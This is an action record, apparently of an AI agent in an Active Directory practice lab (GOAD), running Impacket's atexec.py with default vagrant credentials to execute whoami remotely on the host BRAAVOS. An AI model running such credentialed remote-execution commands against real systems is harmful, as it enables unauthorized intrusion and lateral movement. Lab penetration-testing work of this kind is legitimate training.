# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 atexec 在 BRAAVOS 执行 whoami 获取身份证据","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== atexec vagrant@BRAAVOS whoami ==='; timeout 90 python3 ~/.local/bin/atexec.py vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -10; echo '=== atexec whoami /user ==='; timeout 90 python3 ~/.local/bin/atexec.py vagrant:vagrant@192.168.56.23 'whoami /user' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -10","timeout":240},"identifier":"braavos_atexec_whoami"}
```

